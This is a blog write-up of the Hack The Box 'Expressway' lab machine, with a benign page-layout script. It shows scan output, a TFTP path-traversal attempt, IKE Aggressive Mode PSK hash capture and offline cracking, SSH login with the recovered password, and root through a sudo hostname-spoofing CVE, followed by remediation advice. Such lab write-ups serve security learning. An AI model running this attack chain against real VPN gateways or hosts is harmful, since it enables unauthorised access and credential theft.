---
layout: post
title: "Hack The Box: Expressway"
box: "Expressway"
box_ip: "10.129.238.52"
box_os: "Linux"
box_difficulty: "Easy"
box_image: /assets/images/machines/expressway.png
categories: [hackthebox]
tags: [hackthebox, Vulnerability Assessment, Niche Technologies, Security Operations, IoT, Cryptography, Log Analysis, Password Cracking, SUDO Exploitation]
---

Expressway is an easy-difficulty Linux machine that demonstrates enumeration and exploits the IKE service, a component of the IPsec framework. Upon leaking the Pre-Shared key of the service and cracking it, the retrieved clear-text credentials are used to access the target via SSH. For privilege escalation, CVE-2025-32462 is exploited to get a privileged shell as the root user.

### Initial Enumeration
Nmap scan.
```terminal
┌─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #sudo nmap -sS -sV -sC -T4 -O 10.129.238.52
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-20 08:19 EST
Nmap scan report for 10.129.238.52
Host is up (0.0082s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 8 (protocol 2.0)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=12/20%OT=22%CT=1%CU=39178%PV=Y%DS=2%DC=I%G=Y%TM=6B27D5
OS:EA%P=x86_64-pc-linux-gnu)SEQ(SP=105%GCD=1%ISR=105%TI=Z%CI=Z%II=I%TS=A)SE
OS:Q(SP=106%GCD=1%ISR=107%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=107%GCD=1%ISR=107%TI=Z
OS:%CI=Z%II=I%TS=A)SEQ(SP=107%GCD=1%ISR=10B%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=FF%G
OS:CD=1%ISR=106%TI=Z%CI=Z%II=I%TS=A)OPS(O1=M552ST11NW9%O2=M552ST11NW9%O3=M5
OS:52NNT11NW9%O4=M552ST11NW9%O5=M552ST11NW9%O6=M552ST11)WIN(W1=FE88%W2=FE88
OS:%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW9%C
OS:C=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%
OS:T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD
OS:=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=N)U1(R=Y%DF=N%T=4
OS:0%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
It showed me only one port, 22 (SSH), so I remove switch T4 and add -p- but it ended up with the same output.
So I decide to add -sU to scan UDP ports.
At first tftp looks kinda intresting.
```terminal
┌─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #sudo nmap -sU 10.129.238.52
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-20 08:21 EST
Stats: 0:10:20 elapsed; 0 hosts completed (1 up), 1 undergoing UDP Scan
UDP Scan Timing: About 62.08% done; ETC: 08:37 (0:06:19 remaining)
Stats: 0:13:26 elapsed; 0 hosts completed (1 up), 1 undergoing UDP Scan
UDP Scan Timing: About 80.68% done; ETC: 08:37 (0:03:13 remaining)
Nmap scan report for 10.129.238.52
Host is up (0.0078s latency).
Not shown: 996 closed udp ports (port-unreach)
PORT     STATE         SERVICE
68/udp   open|filtered dhcpc
69/udp   open|filtered tftp
500/udp  open          isakmp
4500/udp open|filtered nat-t-ike
```
I tryed to get a version of that tftp but without results.
```terminal
┌─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #tftp 10.129.238.52
tftp> get ../../etc/hostname /tmp/tftp-hostname
Error code 1: File not found
```
Later on I tryed enumerate files on that ftp, using script from metasploit.
```terminal
┌─[✗]─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #msfconsole -q
[msf](Jobs:0 Agents:0) >> use auxiliary/scanner/tftp/tftpbrute
[msf](Jobs:0 Agents:0) auxiliary(scanner/tftp/tftpbrute) >> set RHOSTS 10.129.238.52
RHOSTS => 10.129.238.52
[msf](Jobs:0 Agents:0) auxiliary(scanner/tftp/tftpbrute) >> run
[+] Found ciscortr.cfg on 10.129.238.52
[+] Found prestige.bin on 10.129.238.52
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
[msf](Jobs:0 Agents:0) auxiliary(scanner/tftp/tftpbrute) >> 
```

### Gaining Accesss

Using tftp I can download the ciscortr.cfg
```terminal
┌─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #tftp 10.129.238.52
tftp> get ciscortr.cfg
```
Found in that file `username ike password *****`
But the password was under stars.
Also I had port 500 UDP, witch it means. It used by Internal Key Exchange (IKE / ISAKMP) to negotiate encryption keys and set up IPsec VPN tunnels.
Using that command `sudo ike-scan -A -P 10.129.238.52` I found hash.
`-A` (Aggressive Mode) 
`-P` (show PSK data for cracking)
```terminal
┌─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #ike-scan -A -P 10.129.238.52
Starting ike-scan 1.9.6 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
10.129.238.52	Aggressive Mode Handshake returned HDR=(CKY-R=e16711b5dd07143a) SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800) KeyExchange(128 bytes) Nonce(32 bytes) ID(Type=ID_USER_FQDN, Value=ike@expressway.htb) VID=09002689dfd6b712 (XAUTH) VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0) Hash(20 bytes)

IKE PSK parameters (g_xr:g_xi:cky_r:cky_i:sai_b:idir_b:ni_b:nr_b:hash_r):
122ead0f8c8dc0961a0e5d677ebf91628397184945fdf4f7818274908a9855212c944d0be6ec42cd0349d6d10ce70bc518589a1abf8c069570354d3a86e356d64003d4384cb025408f8b973f46e00abc7be9714466737e2c680c1d730b6287a34e1ba9248cc3c9d58cecf65d059e37a50275ffdf17c16d02e3fb816439862b26:41b643760523ec43b4d2c05d701a29b95ca4d57f1d5e7243c419710aa58fc3f5816577f41503b0b141c887ce2fd5db602440a176f57c190c41b031ab490a65a43d1bb2157125fc40f62cd9e564262e174a7023e4f9570c1266dff3004db1b28d804f6897b4bd3193902cd391d2e086b76a2a74640d795633d77e1742309b3c3b:e16711b5dd07143a:db81184679989440:00000001000000010000009801010004030000240101000080010005800200028003000180040002800b0001000c000400007080030000240201000080010005800200018003000180040002800b0001000c000400007080030000240301000080010001800200028003000180040002800b0001000c000400007080000000240401000080010001800200018003000180040002800b0001000c000400007080:03000000696b6540657870726573737761792e687462:178ae6de66cd51d62e691d272e082ebfbd884531:370b3132d95bbebc2eca950e1a495036bf750c7820e3d65b51591d64ec16d6f7:6206b35b5701e2402e2f991b2429a4d471834115
Ending ike-scan 1.9.6: 1 hosts scanned in 0.017 seconds (58.22 hosts/sec).  1 returned handshake; 0 returned notify
```
I save that into hash.txt, using tool psk-crack I can crack that hash.
```terminal
┌─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #psk-crack -d /usr/share/wordlists/rockyou.txt hash.txt 
Starting psk-crack [ike-scan 1.9.6] (http://www.nta-monitor.com/tools/ike-scan/)
Running in dictionary cracking mode
key "freakingrockstarontheroad" matches SHA1 hash 9b9619f10296adbd08e78df3d1a5eabb6afc4632
Ending psk-crack: 8045040 iterations in 5.582 seconds (1441323.81 iterations/sec)
```
Gein password `freakingrockstarontheroad` I test those crendetials in SSH.
```terminal
┌─[root@htb-ruvdf2njy4]─[/home/anogota9]
└──╼ #ssh ike@10.129.238.52
The authenticity of host '10.129.238.52 (10.129.238.52)' can't be established.
ED25519 key fingerprint is SHA256:fZLjHktV7oXzFz9v3ylWFE4BS9rECyxSHdlLrfxRM8g.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.238.52' (ED25519) to the list of known hosts.
ike@10.129.238.52's password: 
Last login: Sun Dec 20 13:01:37 GMT 2026 from 10.10.14.241 on ssh
Linux expressway.htb 6.16.7+deb14-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.16.7-1 (2025-09-11) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sun Dec 20 13:51:00 2026 from 10.10.14.241
ike@expressway:~$ cat user.txt 
e0c72a486cf155ca87f316******
```
### Privilege Escalation
I upload linpeas, via python http.server and it sudo privilege escalation. `CVE-2025-32462`
Is a local privilege escalation flaw in sudo that allows a user to bypass hostname-based restrictions in /etc/sudoers by passing a spoofed host name with the -h.
It is kinda intresting because I was a group member of proxy `uid=1001(ike) gid=1001(ike) groups=1001(ike),13(proxy)`
```terminal
ike@expressway:~$ find / -group proxy -ls 2>/dev/null
     1223      0 drwxr-xr-x   2 proxy    proxy          40 Dec 20 11:25 /run/squid
    17693      4 drwxr-xr-x   2 proxy    proxy        4096 Sep 16  2025 /var/spool/squid
    15362      0 -rw-r-----   1 proxy    proxy           0 May 16  2025 /var/spool/squid/netdb.state
    17150      4 drwxr-xr-x   2 proxy    proxy        4096 Sep 16  2025 /var/log/squid
    17151      4 -rw-r-----   1 proxy    proxy         941 Jul 23  2025 /var/log/squid/cache.log.2.gz
    17195      4 -rw-r-----   1 proxy    proxy          20 Jul 22  2025 /var/log/squid/access.log.2.gz
    17207      4 -rw-r-----   1 proxy    proxy        2192 Jul 23  2025 /var/log/squid/cache.log.1
    17222      8 -rw-r-----   1 proxy    proxy        4778 Jul 23  2025 /var/log/squid/access.log.1
```
Now I had to find host that will help me escalate privilege.
```terminal
cat /var/log/squid/access.log.1 | grep .htb
1753229688.902      0 192.168.68.50 TCP_DENIED/403 3807 GET http://offramp.expressway.htb - HIER_NONE/- text/html
```
And found `offramp.expressway.htb`
Also I can found those information in /etc/sudoers
```terminal
# Host alias specification
Host_Alias     SERVERS        = expressway.htb, offramp.expressway.htb
Host_Alias     PROD           = expressway.htb
ike            SERVERS, !PROD = NOPASSWD:ALL
ike         offramp.expressway.htb  = NOPASSWD:ALL
```
```terminal
ike@expressway:/var/log/squid$ sudo -h offramp.expressway.htb -i
root@expressway:~# cat /root/root.txt
c131a8afead3d1f35685bb*******
```
And here it is, got a root.
### Summary

Attack chain: TCP nmap scan showed only SSH, so pivoted to UDP and found TFTP + ISAKMP (IKE) exposed → brute-forced TFTP filenames via Metasploit's tftpbrute to find ciscortr.cfg and prestige.bin → config file revealed a redacted IKE username → used ike-scan in Aggressive Mode (-A -P) to leak the IKE PSK hash → cracked it offline with psk-crack against rockyou → recovered plaintext password and logged in over SSH as ike → found group membership in proxy → searched files owned by that group and found Squid access logs referencing an internal-only vhost (offramp.expressway.htb) → exploited CVE-2025-32462 (sudo hostname-restriction bypass via spoofed -h) using that hostname to run sudo as root.

This box was a great example of attacking a protocol rarely seen in CTF writeups: IKE/IPsec Aggressive Mode, where the PSK hash is exposed to any unauthenticated party who completes the handshake — once leaked, it's just an offline dictionary attack away from plaintext credentials. The privesc chain was equally interesting as a "connect the dots" exercise: a low-privilege group membership (proxy) gave read access to log files that leaked an internal hostname, which was the missing piece needed to exploit a very recent, narrowly-scoped sudo CVE.

Remediation: disable IKE Aggressive Mode in favor of Main Mode (which doesn't expose the PSK hash before authentication), or at minimum enforce a long, high-entropy PSK that resists offline cracking; patch sudo to a version unaffected by CVE-2025-32462; and restrict read access to service logs (e.g., Squid) to prevent low-privilege users from harvesting internal hostnames or other reconnaissance data useful for further attacks.


<script>
document.addEventListener("DOMContentLoaded", function() {
  const content = document.querySelector('.markdown-body');
  if (!content) return;

  // Automatyczne dane z Front Matter na górze strony
  const boxName = "{{ page.box }}";
  const boxIp = "{{ page.box_ip }}";
  const boxOs = "{{ page.box_os }}";
  const boxDiff = "{{ page.box_difficulty }}";

  if (!boxName) return;

  // 1. Tworzymy kontener dwukolumnowy (Sidebar + Tekst)
  const wrapper = document.createElement('div');
  wrapper.className = 'blog-layout-wrapper';

  // 2. Tworzymy boczny panel (Sidebar)
  const aside = document.createElement('aside');
  aside.className = 'dynamic-sidebar';
  aside.innerHTML = `<h3 class="sidebar-box-title">HTB: ${boxName}</h3>`;
  
  const ul = document.createElement('ul');
  ul.className = 'sidebar-menu';

  // AUTOMATYKA: Łapiemy wszystkie prawdziwe podrozdziały (h2) z Twojego tekstu
  const headings = content.querySelectorAll('h2');
  
  if (headings.length > 0) {
    headings.forEach((heading, index) => {
      // Generujemy bezpieczne ID dla linku, jeśli nagłówek go nie ma
      if (!heading.id) {
        heading.id = 'section-' + index;
      }
      
      const li = document.createElement('li');
      // Pierwszy element dostaje klasę 'active' na start
      li.className = 'sidebar-item' + (index === 0 ? ' active' : '');
      li.innerHTML = `<a href="#${heading.id}">${heading.innerText}</a>`;
      ul.appendChild(li);
    });
  } else {
    // Rezerwowy punkt, gdyby w poście nie było jeszcze żadnych nagłówków h2
    const li = document.createElement('li');
    li.className = 'sidebar-item active';
    li.innerHTML = `<a href="#">overview</a>`;
    ul.appendChild(li);
  }
  aside.appendChild(ul);

  // 3. Kontener na właściwy tekst artykułu
  const articleContainer = document.createElement('div');
  articleContainer.className = 'main-article-content';

  // Przebudowa struktury kodu na stronie
  content.parentNode.insertBefore(wrapper, content);
  wrapper.appendChild(aside);
  wrapper.appendChild(articleContainer);
  articleContainer.appendChild(content);

  // 4. Generowanie paska parametrów pod głównym tytułem (h1)
  const mainTitle = articleContainer.querySelector('h1');
  if (boxIp || boxOs || boxDiff) {
    const metaBar = document.createElement('div');
    metaBar.className = 'post-htb-metadata-bar';

    const osIcon = boxOs && boxOs.toLowerCase() === 'linux' ? '🐧' : '🪟';
    
    metaBar.innerHTML = `
      <div class="meta-bar-item">
        <span class="meta-bar-label">TARGET IP:</span>
        <span class="meta-bar-value target-ip">${boxIp ? boxIp : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">OS:</span>
        <span class="meta-bar-value">${osIcon} ${boxOs ? boxOs : 'N/A'}</span>
      </div>
      <div class="meta-bar-item">
        <span class="meta-bar-label">DIFFICULTY:</span>
        <span class="meta-bar-value diff-text ${boxDiff ? boxDiff.toLowerCase() : ''}">${boxDiff ? boxDiff : 'N/A'}</span>
      </div>
    `;

    // Wstrzykujemy pasek idealnie pod główny nagłówek h1 (np. Anogota9)
    if (mainTitle) {
      mainTitle.parentNode.insertBefore(metaBar, mainTitle.nextSibling);
    } else {
      content.insertBefore(metaBar, content.firstChild);
    }
  }

  // Automatyczne przełączanie podświetlenia menu podczas przewijania strony (Scroll Spy)
  window.addEventListener('scroll', () => {
    let current = '';
    headings.forEach(heading => {
      const headingTop = heading.getBoundingClientRect().top;
      if (headingTop < 100) {
        current = heading.id;
      }
    });

    if (current) {
      document.querySelectorAll('.sidebar-item').forEach(li => {
        li.classList.remove('active');
        const a = li.querySelector('a');
        if (a && a.getAttribute('href') === `#${current}`) {
          li.classList.add('active');
        }
      });
    }
  });
});
</script>
